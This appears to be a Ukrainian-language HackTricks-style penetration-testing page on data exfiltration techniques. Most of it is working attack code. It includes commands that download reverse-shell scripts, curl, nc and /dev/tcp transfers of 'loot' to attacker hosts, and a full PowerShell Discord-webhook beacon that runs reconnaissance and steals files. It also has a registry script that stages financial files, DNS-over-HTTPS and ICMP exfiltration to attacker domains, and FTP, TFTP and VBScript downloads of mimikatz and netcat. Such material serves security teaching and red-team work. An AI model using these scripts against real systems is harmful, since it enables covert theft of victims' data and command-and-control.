# <span class="translation-source-anchor" id="exfiltration"></span>Ексфільтрація

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Щоб переглянути наскрізний приклад розміщення викрадених даних у `C:\Users\Public` та їх ексфільтрації за допомогою Rclone для імітації легітимного резервного копіювання, ознайомтеся з наведеною нижче послідовністю дій.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Поширені домени з білого списку, через які можна ексфільтрувати інформацію

Перейдіть на [https://lots-project.com/](https://lots-project.com/), щоб знайти поширені домени з білого списку, які можна використати

## <span class="translation-source-anchor" id="copypaste-base64"></span>Копіювати\&Вставити Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Завантаження файлів

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer, що виводить GET і POST-запити (а також заголовки)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Модуль Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS-сервер**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Якщо засоби контролю вихідного трафіку налаштовані на перевірку класичного **TCP/443**, але поблажливі до **UDP/443**, примусове використання **HTTP/3** може спрямувати передавання через **QUIC** замість TLS поверх TCP. Кінцева точка атакувальника має підтримувати HTTP/3 нативно (наприклад, це може бути зворотний проксі або кінцева точка завантаження, яка вже оголошує `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Дослідницька стаття 2025 року (QUIC-Exfil) виявила, що зашифровані заголовки QUIC і динамічна зміна адрес можуть ускладнити виявлення ексфільтрації на рівні брандмауера порівняно з каналами на основі TLS або DNS, а також продемонструвала метод із адресою, якій надає перевагу сервер, що маскує ексфільтрацію під міграцію з’єднання на боці сервера.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Завантаження в об’єктне сховище за попередньо підписаним посиланням / із делегуванням

Якщо ви можете створити або отримати короткочасну **підписану URL-адресу**, жертві потрібен лише звичайний HTTPS-клієнт. Це дає змогу не встановлювати на хості хмарні SDK або довготривалі облікові дані.<sup>[[8]](#references)</sup> Це також може зливатися зі звичайним трафіком об’єктного сховища.

**Linux / macOS (попередньо підписаний `PUT` для AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (попередньо підписаний `PUT` для AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS для Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Примітки:
- Попередньо підписані URL-адреси / токени SAS зазвичай обмежують **шлях**, **метод HTTP** і **строк дії**.<sup>[[8]](#references)[[10]](#references)</sup>
- Для `Put Blob` в Azure Blob обов’язковим є заголовок `x-ms-blob-type: BlockBlob`.<sup>[[10]](#references)</sup>
- Цей спосіб добре працює з `curl`, `Invoke-WebRequest` або будь-яким власним імплантом, здатним надсилати необроблений HTTPS-запит `PUT`.

### goshs

[goshs](https://github.com/patrickhener/goshs) — це заміна `python3 -m http.server` у вигляді окремого виконуваного файла.<sup>[[4]](#references)</sup>
Він підтримує завантаження, вивантаження, WebDAV, SFTP, SMB, TLS, автентифікацію, посилання для спільного доступу та функції позасмугової взаємодії (OOB) (DNS, SMTP, перехоплення хешів NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Вебхуки (Discord/Slack/Teams) для C2 та ексфільтрації даних

Вебхуки — це HTTPS-ендпоїнти, доступні лише для запису, які приймають JSON і необов’язкові файлові частини. Їх зазвичай дозволено для довірених доменів SaaS, і для них не потрібні OAuth/API-ключі, що робить їх корисними для beaconing із низькими перешкодами та ексфільтрації.<sup>[[5]](#references)[[6]](#references)</sup>

Ключові ідеї:
- Ендпоїнт: Discord використовує https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data із частиною з назвою payload_json, що містить {"content":"..."}, і необов’язковими файловими частинами з назвою file.
- Шаблон циклу оператора: періодичний beacon -> розвідка каталогів -> цільова ексфільтрація файлів -> дамп розвідданих -> сон. HTTP 204 NoContent/200 OK підтверджують доставлення.

PoC на PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Примітки:
- Подібні шаблони застосовуються до інших платформ для співпраці (Slack/Teams), які використовують вхідні вебхуки; відповідно змініть URL і схему JSON.
- Щоб дізнатися про артефакти кешу Discord Desktop для DFIR і відновлення вебхуків/API, див. пов’язану сторінку нижче.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Артефакти реєстру як канал повернення

Коли код уже виконується в робочому процесі збирання або документації та може автентифікуватися в реєстрі пакетів, сам реєстр може слугувати каналом повернення. У прикладах GemStuffer один payload збирав **новий gem** із отриманими файлами відповіді та намагався завантажити його через `/api/v1/gems` RubyGems; інший записував отриману відповідь у `README.md`, видаляв свій завантажувач `.yardopts` і намагався опублікувати **нову версію того самого gem**. Це відрізняється від хука під час встановлення та потребує дійсних облікових даних для публікації й вихідного доступу до реєстру.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Другий варіант використовував **конфігурацію вебхуків реєстру як сховище**, а не як вихідний зворотний виклик. Він стискав відповідь за допомогою zlib, кодував її у форматі Base64, безпечному для URL, видаляв доповнення та розбивав на нумеровані сегменти URL завдовжки не більше ніж 220 символів. Ключ із дозволом керувати вебхуками дає змогу надсилати `POST /api/v1/web_hooks` із параметрами `gem_name` і `url`; `GET /api/v1/web_hooks.json` повертає список збережених URL для цього облікового запису. Нумеровані сегменти разом із маркером завершення дають змогу авторизованому читачеві відновити дані. Хост `example.com` у прикладі був лише заповнювачем у збереженому значенні, а не свідченням наявності робочої кінцевої точки C2 чи успішної доставки.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Для початкового [шляху виконання YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) канал реєстру є лише можливістю після виконання. Успішний `POST` або артефакт, який згодом можна прочитати, потрібно спостерігати окремо; у наведених зразках переважно показано спроби публікації та реєстрації.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Значення Windows Registry для підготовки даних і повернення результатів

За наявності виконання коду на хості Windows і дозволу на запис ключа HKLM вміст файлів можна підготувати в значеннях `REG_SZ` замість окремих файлів. У описаному робочому процесі PowerShell вибирав до 40 файлів за розширенням і розміром, кодував їх у Base64 і зберігав шлях до кожного оригінального файла та закодований вміст у пронумерованому значенні в розділі `HKLM:\SOFTWARE`. Також записувалося значення з кількістю файлів. Це **локальна підготовка даних**, а не ексфільтрація за допомогою самого реєстру; у звіті описано окремі копіювання через SMB та HTTP-завантаження.<sup>[[15]](#references)</sup>

У тому самому звіті описано окрему спробу отримати резервні облікові дані, яка виконувалася через DCOM/CIM і використовувала Remote Registry для повернення результатів із `HKLM\SOFTWARE\VC31`. Результат був невідомий. Наведений нижче скорочений приклад ілюструє шаблон підготовки фінансових файлів, а не той попередній шлях повернення результатів.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Назви значень довільні. У цьому шаблоні лічильник збільшується **до** перевірки закодованого розміру. Скрипт, про який ідеться, також придушував помилки запису. Отже, `FINCOUNT` фіксує кількість файлів, які було розглянуто, а не обов’язково кількість записаних значень; перевірте, які значення справді існують.<sup>[[15]](#references)</sup> Інший шлях повернення даних описано в [Impacket: отримання виводу WMI](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (ексфільтрація в хмару/об’єктне сховище)

Сучасні оператори часто **спочатку накопичують викрадені дані локально**, а потім використовують [Rclone](https://rclone.org/), щоб передача виглядала як звичайне завдання резервного копіювання або синхронізації. Практичний шаблон:

1. Звичайне віддалене сховище (`s3`, `webdav`, `drive`, `mega`, ...)
2. Обгортка `crypt`, щоб **вміст і назви файлів шифрувалися на клієнті**
3. Необов’язкова обгортка `chunker`, якщо провайдер обмежує розмір об’єктів або потрібні менші одиниці завантаження

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Примітки:
- `crypt` може шифрувати як вміст файлів, так і їхні назви.<sup>[[3]](#references)</sup>
- `chunker` прозоро розділяє великі файли на частини та знову об’єднує їх під час завантаження.<sup>[[11]](#references)</sup>
- `rclone.conf` зберігає секрети `crypt` в **обфускованому** вигляді, що не забезпечує надійного захисту даних у стані спокою.<sup>[[3]](#references)</sup> Для короткочасних операцій надавайте перевагу спеціальному тимчасовому файлу конфігурації та видаляйте його після завершення. Якщо його потрібно зберігати довше, надавайте перевагу роботі із зашифрованою конфігурацією (`RCLONE_CONFIG_PASS` / `--password-command`), а не зберіганню незахищеного `rclone.conf` на диску.<sup>[[11]](#references)</sup>
- Якщо цільова система вже синхронізує **OneDrive**, **Google Drive** або **Dropbox**, копіювання здобутих даних у синхронізований каталог дає змогу скористатися вже схваленим клієнтом замість розміщення нового бінарного файлу для передавання.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP-сервер (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP-сервер (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP-сервер (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Клієнт Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali як сервер

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Або створіть спільний ресурс SMB **за допомогою samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) — це альтернатива у вигляді одного бінарного файла, яка надає файли через SMB і перехоплює хеші NTLM від клієнтів, що підключаються.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

У зловмисника має бути запущений SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Якщо на системі жертви є SSH, зловмисник може підмонтувати каталог із системи жертви до системи зловмисника.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Завантажити файл із жертви

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Завантажити файл на пристрій жертви

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

дякуємо **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS через HTTPS (DoH)

Якщо класичний DNS через UDP/53 створює багато шуму або заблокований, але вихідні HTTPS-з’єднання загалом дозволені, звичний шаблон ексфільтрації через DNS-мітки можна обгорнути в запити **DoH** до публічного резолвера. Кожну мітку залишайте значно коротшою за ліміт DNS у 63 байти й використовуйте безпечний для DNS алфавіт, наприклад Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

На авторитетному DNS-сервері для `exf.attacker.tld` відсортуйте запити за числовим префіксом і відновіть потік Base32. Так передавання даних відбувається через HTTPS до резолвера, а не через класичний DNS на UDP/53.<sup>[[2]](#references)</sup>

Щоб скористатися інструментами для повноцінного двостороннього DNS-тунелювання (`iodine`, `dnscat2` тощо), перейдіть на [сторінку тунелювання](tunneling-and-port-forwarding.md).

## **SMTP**

Якщо ви можете надсилати дані на SMTP-сервер, можна створити SMTP-сервер для отримання даних за допомогою Python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) може швидко запустити SMTP-сервер для перехоплення зворотних викликів електронною поштою в сценаріях позасмугової ексфільтрації.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Отримані електронні листи та зворотні виклики відображаються безпосередньо у виводі термінала.
Можна поєднати із сервером DNS-зворотних викликів для повного покриття OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

За замовчуванням у XP і 2003 (в інших системах його потрібно явно додати під час встановлення)

У Kali **запустіть сервер TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP-сервер на Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

На **машині-жертві** підключіться до сервера Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Завантажте файл за допомогою однорядкової команди PHP:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Жертва**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Програма `debug.exe` не лише дає змогу переглядати бінарні файли, а й **може відновлювати їх із шістнадцяткового подання**. Це означає, що, надавши шістнадцяткове подання бінарного файла, `debug.exe` може створити цей файл. Однак важливо зазначити, що debug.exe має **обмеження: він може зібрати файли розміром до 64 КБ**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Потім скопіюйте текст і вставте його у windows-shell — буде створено файл nc.exe.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Передавання файлів до Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS — DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Бекенд `crypt` у Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord як C2 і залишені кешовані докази](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Вебхуки Discord — виконання вебхука](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (аналізатор кешу)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Завантаження об’єктів за допомогою попередньо підписаних URL-адрес — Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: використання функції Preferred Address у QUIC для здійснення атак із викрадання даних](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) — Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Документація Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack — дослідження RubyGems і RubyDoc](https://www.rubyhack.ai/)
- [13] [Дослідження безпеки JFrog — аналіз GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API RubyGems.org — методи gem і вебхуків](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender — 3AM атакує європейські школи](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
